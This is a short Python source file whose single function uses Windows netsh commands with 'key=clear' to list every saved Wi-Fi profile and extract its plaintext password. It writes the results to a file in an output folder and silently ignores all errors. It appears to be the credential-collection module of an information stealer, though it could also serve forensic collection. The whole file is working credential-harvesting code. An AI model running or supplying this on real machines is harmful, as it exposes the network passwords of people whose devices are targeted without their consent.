import os, subprocess, re

def collect(out_dir: str):
    wdir = os.path.join(out_dir, "wifi")
    os.makedirs(wdir, exist_ok=True)
    try:
        names = subprocess.run(
            ["netsh", "wlan", "show", "profiles"],
            capture_output=True, text=True, timeout=30).stdout
        profiles = re.findall(r"All User Profile\s+:\s+(.+)", names)
        lines = []
        for p in profiles:
            p = p.strip()
            try:
                out = subprocess.run(
                    ["netsh", "wlan", "show", "profile", "name=" + p, "key=clear"],
                    capture_output=True, text=True, timeout=15).stdout
                key = re.search(r"Key Content\s+:\s+(.+)", out)
                lines.append(f"{p}: {key.group(1).strip() if key else '<none>'}")
            except Exception:
                pass
        with open(os.path.join(wdir, "profiles.txt"), "w", encoding="utf-8") as f:
            f.write("\n".join(lines))
    except Exception:
        pass
